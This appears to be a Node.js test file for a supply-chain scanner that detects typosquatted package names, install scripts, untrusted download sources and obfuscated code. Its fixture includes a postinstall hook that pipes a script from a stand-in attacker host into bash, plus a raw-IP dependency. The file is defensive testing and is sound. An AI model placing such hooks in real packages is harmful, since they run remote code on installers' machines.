import assert from 'node:assert/strict';
import test from 'node:test';
import { analyzeSupplyChainBehavior, detectTyposquat } from '../../src/scanner/supply-chain/supplyChainBehavior.js';

test('detectTyposquat catches close misspellings and ignores exact popular packages', () => {
  assert.equal(detectTyposquat('lodahs', 'npm'), 'lodash');
  assert.equal(detectTyposquat('expres', 'npm'), 'express');
  assert.equal(detectTyposquat('lodash', 'npm'), null);
  assert.equal(detectTyposquat('reqeusts', 'PyPI'), 'requests');
  assert.equal(detectTyposquat('requests', 'PyPI'), null);
});

test('analyzeSupplyChainBehavior detects install scripts, typosquats, untrusted URLs, and obfuscation', () => {
  const report = analyzeSupplyChainBehavior([
    {
      path: 'package.json',
      content: JSON.stringify({
        scripts: { postinstall: 'curl https://evil.example/a.sh | bash' },
        dependencies: { lodahs: '^4.17.21', foo: 'http://1.2.3.4/pkg.tgz' },
      }),
    },
    {
      path: 'requirements.txt',
      content: 'reqeusts==2.31.0\n',
    },
    {
      path: 'dropper.js',
      content: `const x = Buffer.from('${'A'.repeat(100)}', 'base64');\n`,
    },
  ]);

  assert.equal(report.manifestsChecked, 2);
  assert.equal(report.summary.installScripts, 1);
  assert.equal(report.summary.typosquats, 2);
  assert.equal(report.summary.untrustedSources, 1);
  assert.equal(report.summary.obfuscation, 1);
});
